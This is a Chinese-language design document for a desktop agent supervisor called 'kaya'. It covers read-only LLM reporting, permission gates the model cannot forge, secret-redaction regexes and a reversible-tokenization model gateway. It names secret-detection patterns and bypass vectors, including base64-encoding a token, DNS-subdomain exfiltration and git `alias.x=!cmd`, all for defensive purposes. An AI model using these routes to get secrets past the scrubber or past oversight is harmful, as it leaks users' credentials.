**等待感知与主动汇报**:tab 交互确认提醒的 watcher 为**只读**——只对画面快照做模式匹配,绝不向终端注入输入，摘要出口恒 Strict 脱敏。主动开启 Coding 时，kaya 将本机运行中 Agent（含本机只读 AGY，附只读与当前转态元数据且不含写入/交互通知入口；包含本机 AGY 的只读汇报仅在桌面运行，不挂接 IM 镜像与 Remote SPA sink，也不写入共享 `ConversationStore` / `list_meta`；所有复用共享 `ConversationStore` 的非 AGY 只读汇报一律固定 `allow_local_agy = false`，无论当前是否挂接 IM / Remote SPA）及已授权在线远端非 AGY Agent 的状态和摘要发送给当前 Chat 模型汇报整体；Agent 空闲/完成/报错或等待决策时合并为低频跟进，并可通过 `terminal_read` 只读读取最近输入输出。自动汇报的输入与工具输出恒用 Strict，本回合持有独立脱敏配置，不能被其他并行回合降级；独立 `read_only_report` wire 字段让 Rust 在完整工具装配后只保留 `probe_env` / `list_dir` / `terminal_read` / `agent_state` / `agent_report` 五个必要只读工具，未来新增工具默认排除，`run_shell`、`terminal_write`、任务/日程/配置/Agent 变更、记忆写入及非必要网络工具均不在场，记忆兜底写入也关闭。前端对当前只读回合的 schedule/queue/task mutation 事件按 turn 身份再次 fail-closed，伪造事件不能落 store。报告不消费转发绑定，也不替用户回答菜单。Chat 忙时延后；普通 Chat 起跑失败释放容量或有效外部回合结束时显式促评，Coding 自己的 busy/failed 不自触发循环；关闭模式、换会话或手动停止取消尚未发送的报告。普通 busy / status_update、Agent 出现或退出及点击卡片不触发模型；启动恢复持久化开关只回填事实。已授权在线远端非 AGY Agent（对端权限为 `observe` / `control` 且版本兼容）同样纳入本只读汇报与 `waiting` / `idle` 低频跟进；跨机读取时强制携带 `strict_scrub = true`（对端出口与本机入口双重 Strict 脱敏），且始终受对端 `peers.json` 准入与上述五工具只读白名单约束。

**Agent 态势注入(2026-09-23,v2.4.0)**:coding 模式开启、或当前会话已绑定 agent 时,你的消息前可能拼接一段 `[host] 运行中 agent 态势` 块(每个运行中 agent 的忙/闲/等待确认状态、正在做什么的摘要、权限模式、上下文用量、待办条数),随该回合发送给你选用的模型；桌面端只要本机存在活跃交互式 AGY（无论是否开启 coding 模式）且当回合未扇出到 IM 镜像或 Remote SPA，都会将本机只读 AGY 态势仅作为当回合临时前缀注入桌面 LLM 请求（含 Codex 主聊天），既不写入共享 `ConversationStore` / `list_meta`，也不随 `UserMessageCommitted` 扇出到 IM 镜像或 Remote SPA；一旦挂接 IM 镜像或 Remote SPA，该普通桌面回合即禁用本机 AGY 态势与工具（`allow_local_agy = false`）。态势内容全部来自 watcher 事件出口——到达注册表前已经过 output scrub(第四关)与 finalize,信任等级与上文的绑定前缀 / excerpt 注入一致;运行中 agent 状态注册表(`agents/state_registry.rs`)是纯内存结构(`Arc<Mutex<HashMap>>`),不落盘、不含任何密钥面;tab 关闭或 agent 退出后,该条目在 watcher 下一轮对账(约 2 秒)即被标记退出、从快照与态势注入中消失,退出条目 10 分钟后从内存清理。协作 Agent 态势注入按会话做内容指纹去重(指纹只按状态/摘要/权限/上下文/待办等稳定字段计算,「N 分钟前」的分钟滴答不触发重注;内容不变 5 分钟内不重复注入),指纹表同样纯内存。IM 与 Remote SPA 入口仍设 `include_local_agy = false`（仅保留非 AGY 本机及已授权在线远端投影）；在跨机协同 v2（单脑架构）下，不再存在对端 LLM 回合，本机桌面与 IM 的态势注入统一合并来自内存 `RemoteAgentRegistry` 的已授权在线远端非 AGY Agent 投影（未授权零出站广播，远端 AGY 绝对排除）。

**协调事件与项目元数据(2026-11-02,Agent 协调阶段一)**:上述 AgentStateRegistry 仍是纯内存 watcher 投影，不落盘；新增的独立 Coordination Engine 在 `~/.kaya/coordination/work.sqlite3` 持久化 Trigger / Decision / Disposition / Source 游标、事务 Outbox 记录与 canonical directory / observed-root 项目元数据。它只保存稳定事件 ID、脱敏引用、来源 / 时间 / 实例代际和项目路径，不保存 guarded 用户正文、终端输出、env、API key、token 或自定义鉴权头。Chat 与 watcher 的生产事件不创建待执行 Outbox，也不触发任务调度 cutover；`scheduling_authority` 保持 legacy，既有 ToDoList 写路径不变。数据库与 WAL / SHM sidecar 权限 0o600、目录 0o700，加入控制面拒写与 IM 敏感拒读（且跨机节点无通用文件读取入口），诊断导出排除；app_log 只记固定错误码和计数。项目 canonical_root 与 observed_root 均属本机路径元数据，阶段一不扫描项目内容、AGENTS.md、技能或 MCP，也不因此扩大 trusted root。

当前缺少连续后代 / 原生任务终止证明，进程组退出也不能证明逃逸后台任务已经结束；所有平台普通任务已实际投递的 Claim 保守保持 held，不凭 Idle、主 PID 或进程组消失生成释放与验收。

**可靠工作与受控协调(2026-11-03,阶段三至五)**：同一数据库追加 Mandate / WorkItem / Assignment、预留与执行 Claim、固定效果回执、验收 / 产物元数据、不可变计划与依赖绑定、主动规则 / 停滞 / Watchdog 回执和外部 Source 引用。只存 typed 白名单标量、脱敏摘要、身份、时间、哈希与引用；不存用户请求正文、代码、终端输出、环境值、鉴权头、模型 prompt / response 或凭据。摘要与 LLM 视图均 Strict scrub，回执大小有界。任务权威默认 legacy，仅本机用户显式迁移，migrating 双方停写；切换后旧 localStorage 备份仅供审计，恢复旧写者必须经过停写、未知投递对账与反向检查点。旧 failReason / verdictSummary 不自动成为执行终止或验收证明。计划批准和接管只能由本机用户创建授权；LLM、远端节点、Bot 与外部 PR / CI 事件不能伪造批准。依赖只交接批准的验收 / 产物引用，不复制其他项目正文。默认 observe 不执行；auto 受用户规则、当前 Policy、项目与执行授权、只读 / 真正隔离边界限制。没有目标语义时只观察。停滞记录不存屏幕内容；独立模型 Watchdog 已退役（不再签出新预留或触发模型调用，旧策略字段与诊断回执保持可读，启动事务取消旧 pending，详见 §8.5）。协调引擎仅在本机运行（不再提供跨机 peer 工作视图或跨机派发），外部导入只能增加受范围限制的上下文；升级恢复（`WorkStore::recover()`）对结果未知的历史跨机执行不伪造终止或释放——`unknown` 回执与非零子执行计数原样保留，无权威零投递证明或完整终止证明的 `held` Claim 保持 `held` 并标记为 `unknown`，受影响的本机开放工作收敛为 `waiting_on = person` 等待人工核验（不滞留于 `worker` / `delivery` 等待态），且全部沿用数据库控制面拒写、IM 敏感拒读、权限与诊断排除边界。

每次实际按键的最终数据库许可使用同一个写锁快照，释放事务后只保留不可序列化的内存回执，逐字绑定裁决时的当前工作目录；随后真实复核原进程身份，再以不等待锁的方式检查原写域、当前画面、安全采样与回执代际。并发权限提交、进程变化、未消费观察或在途采样都会拒绝本次写入。通过检查本身不算输入尝试；只有实际 writer 无等待撤销旧菜单票成功后，才在 OS 调用前激活本次输入证明，未写时不能把预测回显当作自己的输入。全部 WorkStore 连接的提交通过 `<db>.gate-epoch` 共享原子代际撤销旧回执，覆盖同一控制目录下的应用进程；文件只含固定格式及计数，沿用控制目录拒读 / 拒写、诊断排除和 0o600 权限，固定 inode 不做删除或替换。跨机准入文件 `remote/peers.json` 独立采用 `fs2` 跨进程文件锁（`peers.lock`）+ `O_NOFOLLOW` + `fchmod(0o600)` 原子重命名（详见 §4.9），不使用 `peers.json.gate-epoch`。这里不保存画面、输入、权限正文或凭据，也不建立跨设备原子事务。已经退出且没有待消费事实或在途采样的空历史不会阻塞其他会话。

本机协调派发的能力许可使用一次 `BEGIN IMMEDIATE` 权威 SQL 快照读取全部 projects、roots、grants 与 capability snapshots，并绑定该快照的数据库回执。live cache 仅供 preview，不提供实际写授权。 授权内容实变时在同一 SQL 事务撤销原能力快照，扫描完成前拒绝基于旧 Ready 快照签发新许可；完全不变的授权保留原快照。仅存内存的 `ExecutionCapabilityPermit` 同时绑定原强实例、cwd、完整协调事实、最早事实 / 快照到期时间、本地投影发布版本和模型库源票。签发使用同 registry 锁复制的固定输入；末端在活 registry try 锁内逐字比较事实与 cwd，只 try-read 本地发布票并原子复验数据库、模型库票，不重跑文件系统、actor 或 read_model。本地投影发布屏障仍覆盖 SQL 提交到内存更新的完整区间；取消、恐慌或结果不确定时停止签票，不能因 Future 已结束就认定排队 SQL 没有提交。这些证书不进入数据库、IPC、诊断导出或模型请求，不冻结外部文件系统。

Busy / Waiting 的范围证据与原帧一同保留采样时的 cwd、项目和 canonical 根；历史消费不再用当前目录或重链后的路径追认旧范围。未知范围保持保守占用。只读 Read Model 使用最多 4096 条内存 cwd 映射，失败、淘汰、恢复及迟到解析均不会重新启用旧 alias；冷启动等待真实采样，读取投影不触碰断开的挂载。解析票、顺序水位和帧证明均只在内存，不新增正文、终端输出或凭据持久化；实际执行仍独立读取权威项目快照并核验真实路径。

模型能力目录固定从 engine configured HOME 下的 `.kaya/model-library.json` 真实读取，在同源进程内 Source 锁及固定 inode 控制锁内完成读库、解析、纯能力投影与源票签发，不使用 mtime 或旧 engine cache 兜底。缺库按原 load 语义作为合法空库，其余读盘、格式、控制头或锁错误均拒绝签票。`model-library.json.gate-epoch` 只含格式和原子计数，权限 0o600，运行期间不能删除、原子替换或重置。全部主库保存经 `write_store` 在同一控制锁内于保存前后撤销旧票，覆盖 `write_with_backup` 的首写、备份、临时文件、sync、rename，以及成功、错误和 unwind；整轮 `STORE_LOCK` 读改写仍只在进程内串行，不扩大为跨进程 RMW 事务。模型库及该 clock 文件族的点后缀、可匹配它们的通配形态均受 Rust / TS 控制面拒写、IM 敏感拒读（且跨机节点无通用文件读取入口）和诊断导出排除保护。模型目录快照与源票不序列化，Debug 不输出内容，不增加模型请求、终端正文或凭据的持久化。

正式派发的原生身份与新鲜 Idle 事实在写检查点复验；正文与提交之间的精确输入回显证明只在内存短期存在，绑定本次效果、Claim、正文哈希与原写域，不落屏幕正文。首次实际写入保留原写域用于退出对账与本机用户完成；所有完成入口均按 Claim 持原域租约至事务提交，不能因 PTY 换代或删除绕过旧在途 IO。只有原任务及全部后代的终止证明完整（或投递前的权威零投递证明）、原域在途 IO 收口且无子执行才可释放 Claim；原进程 / 进程组消失本身不满足该证明，退出也不会生成验收或复活停止的工作。计划 Context 订阅由原持久用户 Trigger 的会话产生，不信任批准请求自报会话。

legacy 感知 / 反思的结构化任务参数使用本回合短引用，真实任务 ID 通过仅用于 host 回合的 queue_item_ids 元数据向量在 Rust 工具内还原；只映射现有 snapshot 成员，不是授权，不持久化映射。普通摘要、证据及输入的 PII / secret 脱敏保持不变。

legacy 本机工具固定请求首次读取的 writer epoch；后续迁移与撤回不使旧请求重新有效。SQL 权威快照签出的 GateReceipt 只存内存，在每次正文 / 提交 / 补提交前通过无等待检查复验；菜单票锁竞争或回执失效拒绝后续字节，已可能写入的正文仍隔离原输入域。这不扩展授权范围，也不记录派发正文。

**项目能力接入(2026-11-02,Agent 协调阶段二)**:项目内容扫描只有在本地用户于运行中 Agent 侧栏显式点击「项目能力接入」并勾选授权范围后才会发生；LLM 工具、IM 与远端节点不能调用该命令，也不能扩大授权根。授权范围 = 当前实例 cwd 对应的项目根（后端复验，前端不传路径）+ 用户逐项确认的标准 Agent 用户配置根 + 用户手填的项目外额外目录；所有根 canonicalize、拒绝符号链接与非目录，读取通过目录句柄 beneath 白名单路径进行，不执行项目脚本、hook、MCP 命令、Agent CLI 或 Git 子进程。授权登记与扫描均在规范化前锚定原始 no-follow 对象（Unix 比较 dev/ino；Windows 使用 `OPEN_REPARSE_POINT` 原句柄的卷序列号 + 文件索引并拒所有 reparse point），与规范化后及随后每次重开的句柄逐一比对；文件或目录被替换即拒绝。接入、刷新与撤回共用每 `(project, agent)` 锁，扫描前重读持久授权，撤回后不发布旧快照。文件以保留范围约束的非阻塞方式打开，再按句柄确认普通文件，拒绝 FIFO 等特殊文件，避免阻塞扫描和撤权。目录枚举实际尝试最多 256 次，之后才筛选与排序。

持久化的能力快照只保存：能力名称 / 类型 / 作用域 / 启用与自动、手动调用语义；由已知工具名推导的 read / write / execute / network 限制；已知模型能力要求；授权根内**相对路径**、内容 SHA-256 与观察时间；以及 model / thinking / permission 等白名单标量与来源。**不保存**规则 / 技能 / 子 Agent 正文、description / when-to-use、MCP command / args / URL / env / headers、provider 配置、API key、token、secret、自定义鉴权头或任何通用配置文件副本。所有将进入 LLM 视图的名称、来源和配置标量在构造与视图出口都经 Strict scrub。快照随项目与 Agent 独立保存，撤回只删除该 `(project, agent)` 的授权与快照；项目最后一个授权撤回后降为 metadata_only。扫描失败保留上一快照但标记 degraded，有效能力降为 unknown。这些事实与项目能力落盘不推进 work_revision、不设置任务调度 tombstone、不改变 legacy 任务写权限。

本机用户显式选择工作并发送的后续指令，先经 Strict guard，再绑定原工作、项目、动作和资源范围。正文仅进入有界进程内 vault（单条最多 32KiB、32 条、合计 512KiB、15 分钟 TTL）；协调数据库只存随机引用、内容哈希及执行身份，不存指令正文。应用重启、正文过期或缺失时不会回退发送原任务 goal。普通聊天、Context 订阅和 Bot 不因关联工作而自动派发。本机后续指令按每次 attempt 的完整身份核验；超时和可能已写的结果不作为自动重发依据。送达状态与原任务状态分开保存和展示，不由接续输入产生任务完成证明。已释放工作的恢复只从原强实例或原批准计划取得精确目标，并在同一 Source 事务创建绑定新指令的新预留；旧验收记录保留。原实例丢失、换代或旧执行未结清时不会转发到同 pane 的其他进程。

能力文件读取、目录枚举或预算耗尽均属于不完整扫描，发布固定错误码和 Degraded 状态，不能静默启用低优先级同名能力。诊断不含文件正文、绝对路径或底层错误内容；Kimi flat skill 的正文首行只用于验证 description 是否存在，不写入快照。合法缺省目录与根内链接分别按可选缺省和原授权目录句柄处理，逃逸 / 悬空链接仍拒绝。工作面板的可见性轮询仅读取现有脱敏投影，不启动模型回合。

**编程规范注入(methodology.md,2026-09-25)**:`~/.kaya/methodology.md` 是你放在 trusted root 内的自建编程规范文件;总指挥角色段的注入条件满足时(terminal_write 与 agent_state 同在工具表),其内容随 system prompt 原样发给你选用的模型。**注意:注入不经过 output scrub**(与 trusted read 的 `cat` 路径不同——cat 读出仍会过第四关脱敏,system prompt 注入是原样直达),写入该文件前请自行确保不含敏感信息;文件本就在 trusted root 内,注入不扩大 LLM 的可见面。超过 640 字节按 UTF-8 字符边界截断(防大文件挤占 system prompt 预算)。文件不存在或为空时注入内置默认规范(zh/en),与用户文件无涉。

### 7.8 v3.0.7 scrub 加固批次(2026-10-08,四路审计修复,两侧镜像同步)

- **未闭合 PEM 兜底(P1)**:run_shell 的 100KB cap 与 terminal_read 的窗口截断都发生在 scrub **之前**,截断点切进 PEM 时 END 标记丢失、整块正则失配,base64 碎片(<20 字符)会漏出。`scrub_text` 新增截断 PEM 检测:未配对的 `-----BEGIN … PRIVATE KEY-----` 从其位置 redact 到文本尾,未配对的 END redact 文本头到该 END,类别 `private-key-truncated`,Tier 0 紧跟整块匹配之后跑 —— 对所有调用方(run_shell / terminal_read / agent_report / 用户输入 guard)统一生效。截断顺序不可颠倒(scrub 后截断会把 placeholder 切半,且输出上限是硬约束),兜底做在 scrub 内部。
- **entropy 字符类补 `_` `-`(P2)**:此前 `[A-Za-z0-9+=]{20,}` 把 `rk_live_…` / `whsec_…` / `AGE-SECRET-KEY-1…` / Cloudflare token 等下划线/连字符分段 token 切碎漏网。补字符后配三重守卫:含 `-` / `_` 的命中要求三类字符多样性 + 含数字,canonical UUID 显式放行;`/` 仍不收(macOS 路径误伤先例)。同批对照 gitleaks 补 8 条 Tier 0 pattern:`rk_live_` / `rk_test_`(rollbar-token)、`whsec_`(slack-signing-secret)、`AGE-SECRET-KEY-1`(age-secret-key)、`dckr_pat_`(docker-pat)、`ntn_`(notion-token)、`sbp_`(supabase-token)、`lin_api_`(linear-api-key)、Slack webhook URL(slack-webhook-url)。`[REDACTED:…]` placeholder 有边界守卫,防 widening 后的 entropy 二次吞并。**已知取舍(残余误伤面)**:用户自填的「全大写 + 数字 + 连字符」标识符(构建号 / 工单号,如 `E2E-SCHEDULED-PROMPT`)能通过「三类多样性 + 含数字」守卫,会被用户输入 guard 当 secret 脱敏 —— privacy-first 刻意接受;e2e fixture(`tests/e2e/schedules.spec.ts`)已因该形态调整。
- **AWS_KEY_RE 对齐(P3)**:双侧统一 —— key 名后引号容忍(`"aws_secret_access_key": "…"` JSON 形态)+ 裸 `AKIA[0-9A-Z]{16}` 分支 + value 前后引号容忍。裸 40 位 secret access key(无前缀、含 `/`)刻意不做上下文无关匹配(误杀面大),兜底靠 key 名锚定(本条 + env-var-secret + `scrub_env_value`)。
- **Bearer 放宽(P4)**:Rust 原要求 token 含 1–2 个 `.`(只认 JWT 形态),不透明 bearer token(OAuth 网关 token 等)漏;双侧统一为无点要求 + body 最小 8 字符(「Bearer bonds」类自然语言不误吞)。2026-10-09 round-2 补:TS 侧大小写口径对齐 Rust 的 `(?i)`(`BEARER` / `AUTHORIZATION` 任意大小写都命中;`eyJ` JWT 分支保持大小写敏感)。
- **env 快照 scrub 带 KEY 名(P5)**:boot 环境快照此前逐 VALUE scrub,名字锚定的 pattern(AWS_KEY_RE / env-var-secret)不可达,`AWS_SECRET_ACCESS_KEY` 的 40 位值会原样注入子进程 env。新公共 helper `kaya_core::llm::scrub::scrub_env_value(key, value)`(桌面 + CLI 共用):对 `key=value` 整体 Strict scrub 后剥前缀拿回 value;key 名也在 redaction span 里时整个 placeholder 当 value(fail-closed)。
- **URL 凭据口径统一(P6)**:PASSWORD_IN_URL_RE 协议清单补 `ftp|ssh|git|clickhouse|nats|kafka|ldap`;TS 的 url-credentials 从仅 http(s) 放宽到 Rust 的任意 scheme `user:pass@` 口径(两侧左起匹配语义逐字一致,registry 顺序同步对齐防类别漂移)。
- **API_KEY_RE key 名后引号(P3-余)**:`{"api_key": "…"}` 形态 key 与冒号之间的 `"` 此前使正则失配(非 `sk-` 前缀的短值会漏),双侧补 `['"]?`。
- **watcher excerpt / 状态摘要恒 Strict(P7)**:interaction watcher 的全部出口与远程链路(interaction_answer / agent_status)此前取用户 scrub 档位 —— 被动采集的屏幕内容不应随用户档位降级;现与 `llm_decide` 画面摘要同口径恒 `Strict`。
- **list_dir 输出过 scrub(F2)**:目录列举的文件名此前不过 scrub(`backup-sk-….txt` 这类文件名会把 secret 形态带进上下文);现输出统一过共享 scrub 档位(与 run_shell / terminal_read 同一档,Tier-0 恒生效),metadata 带 `hadRedactions`,普通文件名不受影响。

### 7.9 encoded-secret 解码重扫层(2026-10-08,单层 base64/hex)

**动机**:§12 此前自认「base64 编码过的 secret 拦不住」—— scrub 是正则,`echo "$TOKEN" | base64` 形态的载荷不进任何 Tier-0 模式;entropy fallback 的字符类又刻意不含 `/`(macOS 路径误伤先例,§7.1),含 `/` 的标准 base64 串连 entropy 都兜不住。绕过 scrub 进上下文的内容还可经 DNS 子域编码外发(见 §5.1 的 CVE-2025-55284 条目)。gitleaks v8.26+ 已用「decoder:base64/hex 解码后递归重扫」解决同类问题,本节是其**有界**移植。

**语义**:对文本中 base64 / hex 形态的候选 span,解码后用 **Tier-0 具体 secret 模式集**(provider tokens / API_KEY_RE / AWS_KEY_RE / bearer / JWT / PEM BEGIN 标记 / password-in-url / DB URL 等现有静态正则,Rust 侧直接复用 `tier0_core`,两侧模式表天然不漂移)重扫解码结果;**仅当解码结果命中具体模式时**,把原始编码 span 整段替换为 `[REDACTED:encoded-secret]`。解码无命中 → 原文保留(sha256 hex、随机 base64、PEM 公钥 body 一律不动 —— **按构造零误报**)。

**边界与护栏(Rust `scrub.rs::scrub_encoded_secrets` ↔ TS `scrubber.ts` 的 encodedSecretB64 / encodedSecretHex 条目,逐字一致)**:

- base64 候选 `[A-Za-z0-9+/\-_]{24,}={0,2}`,总长度 ≤ 4096;span 含 `-`/`_` 时按 base64url 解码(混含 `+`/`/` 的形态两侧同规则跳过);
- 长度必须是 4 的倍数(canonical padding)才尝试解码 —— Rust engine 默认 RequireCanonical,TS `atob` 对缺 padding 长度反而宽容,不显式卡齐会两侧漂移;
- hex 候选 `[0-9a-fA-F]{40,}`(ASCII `\w` 边界 = JS `\b`),偶数长度、≤ 4096 字符,按字节对解码后 lossy UTF-8(`from_utf8_lossy` ↔ `TextDecoder` 默认 U+FFFD replacement,同义);
- **深度 1**:解码结果只过 Tier-0 模式集(不含本层、不含 entropy),不再二次解码 —— 多层嵌套编码仍是已知边界(§12);
- 跳过 PEM 块内候选与两侧恰是 `[REDACTED:...]` placeholder 边界的候选(复用 entropy 的守卫做法);
- 只对候选 span 解码,不做全文本解码尝试,性能有界(scrub 跑在每个 ≤100KB 的工具输出上);
- **已知差异(2026-10-09 review)**:Rust `general_purpose` engine 对 non-canonical base64 trailing bits 拒绝解码(原文保留),TS `atob` 不校验 —— 对抗性构造的 non-canonical span 可能 TS 侧解码(并 redact)而 Rust 侧不动。仅蓄意构造的输入可触发;canonical 编码器的输出必然 canonical,不会命中该差异。

**调用位置(parity 硬约束)**:Tier 派发之后、high-entropy fallback **之前**(具体 pattern 先赢类别的既有哲学;entropy 能抓的多数 span 会被它先抓,本层补的是 entropy 字符类/多样性守卫漏掉的)。所有档(Minimal/Balanced/Strict)都跑 —— 它是 Tier-0 语义。测试:Rust 9 个 fixture(`encoded_secret_*`)与 TS 镜像逐一对齐 —— 含 `/` 的标准 base64、base64url、hex GitHub PAT 命中;裸 sha256 / 随机 base64 / PEM 公钥 body 不动;双重编码不递归;>4096 span 跳过;placeholder 相邻/重叠不错吞。

### 7.10 任务队列感知:git 摘要采集与 evidence 字段(2026-10-10)

- **git 摘要是 kaya 自采,不是 LLM 发起**:perceive / report 回合前由
  Rust `task_repo_digest` 命令以 `std::process` 直起 git 只读子命令
  (`rev-parse` / `symbolic-ref` / `status --short` / `diff --stat HEAD` /
  `log --oneline -8`),**不经过 run_shell / policy gate**;不带 stdin,
  `--no-optional-locks` 禁 index 写入。已关闭全部已知 repo 可控执行面
  (2026-10-10 round 6/7 实测):`-c core.pager=cat` 禁 pager、
  `-c core.fsmonitor=false` 禁 fsmonitor 钩子、`-c log.showSignature=false`
  禁签名验签(repo 的 `gpg.program`)、属性过滤(`filter.<driver>.clean`)
  在 git≥2.40 经 `GIT_ATTR_SOURCE`=空 tree 完全关闭 —— 旧版 git 残留
  理论面:repo 提交的 `.gitattributes` 指向的 filter driver 在 re-hash
  时执行(利用前提是本地 `.git/config` 已被写入 driver 命令,与恶意
  仓库本身已能代码执行的前提同阶)。另剥离进程环境的 11 个 GIT_* 变量
  `GIT_DIR` /
  `GIT_WORK_TREE` / `GIT_COMMON_DIR` / `GIT_INDEX_FILE` /
  `GIT_OBJECT_DIRECTORY` / `GIT_ALTERNATE_OBJECT_DIRECTORIES` /
  `GIT_CONFIG_COUNT` / `GIT_CONFIG_PARAMETERS` / `GIT_CONFIG_GLOBAL` /
  `GIT_CONFIG_SYSTEM` / `GIT_EXEC_PATH`(防重定向仓库 / 注入 config /
  重定向子命令解析路径);5s 超时 +
  kill_on_drop。**LLM 的 run_shell 不放开 git**(执行面含
  `-c alias.x=!cmd` / `--exec-path` 等,子命令白名单是独立的 v2 工作)。
- 拼接输出先截断 4KB(char boundary 回退)、过 **Strict output scrub**、
  scrub 后再复查一次 4KB 截断(占位符替换可膨胀反弹超限,2026-10-10
  round 5)才进 prompt;cwd 取 OSC 7 跟踪值(与 terminal_read 同源)。
  审计只记「采集了哪个 pane、产出字节数」(app_log tag `repo_digest`),
  不记内容。
- `task_queue report` 新增可选 `evidence` 字段(≤500 字符,前端
  fail-closed 校验):内容是 LLM 对已过 scrub 证据的**引用摘要**
  (如「git log 新增 2 个 commit」),不携带证据本体;随 done/failed
  条目持久化在 localStorage persist(与其他任务字段同级,不进
  ~/.kaya 审计流)。
- report 汇报回合的 agent 自报(terminal_write)仍走既有授权卡
  (controlGrants),授权面不变;coding 关闭时退化只读汇总。

### 7.11 网关可逆令牌化(2026-10-13,模型网关 Phase 1)

**定位:与 5 道关卡并行的第二条隐私管线**。5 道关卡管的是 kaya Chat
自己的 LLM 流量;被驾驶的编程 agent(claude-code / kimi-code /
opencode / codex)此前**直连 provider**——整个仓库的文件内容、diff、
终端输出直发模型,kaya 没有任何检查能力(结构性缺口:不在流量路径上
就永远不可能检查)。模型网关把脱敏层放到流量路径上:接入后(2026-10-14
起收敛以 per-agent 开关为前提,见本节末「接入与退出」)agent 的配置被
收敛为网关形态(base_url 恒指 `http://127.0.0.1:<port>`,
写配置仍走既有 apply_config/sync 机制),agent 的全部 API 请求经本机
回环网关转发,出站前过**可逆令牌化**管线。它不是「第 6 关」
(policy/safety/execute 隔离的概念不适用于纯转发),检测规则与 Chat
scrub 同源(kaya-core `scrub.rs` 的 `gateway_rules()` 导出,规则演进
遵守既有「Rust 表 + TS 镜像同 PR」纪律)。

桌面 Chat 由本机 Codex App Server 执行，模型请求绑定用户选择的网关路由。网关不可用时请求停止。普通本机交互回合可通过独立进程读写 `~/.kaya/` 中的一般文件 和明确授权给 Codex 的项目，包含普通配置、历史、记忆和 Git 文件。宿主保护项除外。工作区命令的网络连接由系统沙箱阻止。该权限不授予只读监督、临时交接或远端任务。凭据由宿主管理，个人终端的 `~/.codex/` 不作为 Chat 的数据目录。

**管线三段**(spec §3/§5/§6):

1. **出站**:before_request hook 对请求体文本字段(messages content /
   tool 描述等,按协议 schema 逐字段)跑检测规则,命中内容替换为
   **形状保持令牌**(`sk-…` 形态只换字符段、邮箱保留域名结构、手机号
   保留位数与前缀段、JWT 保持可解码性;2026-10-22 起身份证号 / 银行
   卡号也从 opaque 的 `kaytok_…` 改为形状保持——身份证号令牌是等长
   数字串且 GB11643 校验位合法,银行卡令牌保留分隔符位置且 Luhn 校
   验合法,模型看到的是一个「正常的身份证号 / 银行卡号」,无从分辨
   被动过手脚);同一 hook 把 `kaya/<slug>`
   model 别名(slug 定格不可变;2026-10-16 供应商分层起 slug 是
   **模型级**(由模型 id 派生),缺失时回退 `kaya/<legacy_entry_id>` →
   `kaya/<provider_id>` 两档 legacy 形态,网关双查永久可解析,路由
   同构)重写回真实 model、把占位 token 换成真实 key(见下)。
2. **映射**:令牌 = f(HMAC(secret, 本机随机密钥), 目标形状)——
   **内容寻址**:本机密钥与令牌格式相同时,同一内容跨请求 / 跨会话 /
   跨 app 重启均得到同一令牌。
   理由:prompt 前缀缓存可在首次改写后继续命中(随机
   令牌会让缓存全灭);同一实体(如小说人物「张伟」)在所有会话映射
   到同一假名,模型看到的文本前后一致。本机密钥
   `~/.kaya/gateway/token.key`(0o600,首启随机生成;轮换 = 全量令牌
   失效、缓存集体 miss 一次)。
3. **入站**:after_response hook 按 JSON/SSE 载体做令牌 → 真值还原。
   JSON 字符串先解码;Chat `function.arguments`、Responses `arguments`
   与 Anthropic `partial_json` 的内层 JSON 独立转义,随后再编码外层响应,
   保持引号、反斜杠与换行的真实语义。SSE 参数按 response/call/index
   隔离 hold-back 滑窗,令牌跨网络 chunk 或参数 delta 事件拆分仍可恢复;
   Responses custom tool 的 input/delta 使用独立的自由文本滑窗,不套用
   function arguments 的内层 JSON 编码。
   agent 收到的工具参数(write_file 内容等)与助手文本都是真实值。
   **模型全程只见令牌**;
   网关日志 / 审计只见令牌与计数。

**Responses→Chat 的 developer 角色契约(2026-11-26)**:默认 `Preserve`,
官方 OpenAI 与未知上游原样保留 `developer`;DeepSeek 和已实测拒绝该角色的
Kimi Coding 使用 `System`,只命中精确 HTTPS、默认 443、无 userinfo 的
`api.kimi.com`。通用与 Codex 转换共用这一策略,消息顺序、user 正文、媒体、
工具和 refusal 不变;HTTP、非标端口、相似 host 或其他未知上游不猜角色,
上游 400 后也不暗中改写或跨协议重试。Kimi 的 `system` 角色仍使用数组
content；该具体 `system + 数组 content` 形态目前只有 mock 证据，尚未取得真实
Kimi 验收，不能把角色与顺序回归表述为真机兼容确认。

**Codex `apply_patch` 工具桥接(2026-11-21,Responses→Chat)**:仅已验证
Codex token 可启用;无 token 或未知 token 始终走通用转换,不开启此桥接、
namespace、全局接管裸模型名或 Codex reasoning replay。适配层把入站
`custom apply_patch` 精确改写成一个 Chat function(参数为完整原始 patch
文本),回程把上游调用严格解包回 `custom_tool_call`。桥接是**纯形状转换**:
发生在出站脱敏 / 令牌化**之后**、入站还原**之前** —— 被令牌化的 patch
内容经既有 Responses custom tool 自由文本滑窗原样还原;`tool_search` /
`web_search` 声明被省略(适配路径不提供搜索)。**网关不执行任何工具**、
不做客户端侧授权决策,可执行性判断仍归客户端;参数形状不符或缺明确
`tool_calls` 终局只发错误终帧,不交付半成品 item。

**Codex namespace 展平(2026-11-25,Responses→Chat)**:仅 Codex 专用转换把
`type=="namespace"` 工具组中的合法内嵌 `function` 成员按请求级固定别名展平为
Chat function:`<净化名前 27 字节>_kns_<sha256(带长度前缀的 namespace,name) 前
16 字节>`(≤64 字节,双向映射)。namespace 工具组的 `name` 必须是字符串:缺失 /
`null` / 非字符串整单拒绝(即使 `tools` 为空数组);`multi_agent_v1` 在检查
`tools` 数组前即整组省略,其它组合法组名缺 `tools` 才拒绝。省略可选声明后仍
拒绝 `required`。`""` 与 `functions` 是默认组,成员保留原名并参与别名冲突闸;
同一别名对应不同身份或与默认 function 名冲突时整单拒绝。历史
`function_call` / `function_call_output` 与显式 `tool_choice` 上的 `namespace`
值只在缺省 / `null` / `""` / `functions` 时视为默认,其它字符串是显式
namespace。原 namespace 明文不上行:工具声明、历史与显式选择都改写为同一
别名。历史引用不激活回程:只有本轮 `tools` 实际声明的别名才恢复为
`(namespace, name)`;仅历史出现的别名按 `Upstream` 失败,不交付可执行项。
显式非默认 `tool_choice` 的目标必须是本轮已声明工具;整组 namespace 选择、
`multi_agent_v1` 具名选择、组内嵌套 `custom` / 搜索等非 function 成员、
非字符串 namespace 与未声明目标在转发前拒绝。`apply_patch` 桥接、失败终局与
`tool_search` / `web_search` 省略边界不变。通用(非 Codex)转换仍在工具声明处
拒绝 namespace;通用历史项按既有未识别项规则忽略,不新增拒绝。别名是稳定
命名而非安全凭证或匿名化保证:它由原 namespace/name 确定性派生,原 namespace
可被验猜,不得把该哈希描述成隐私保护。

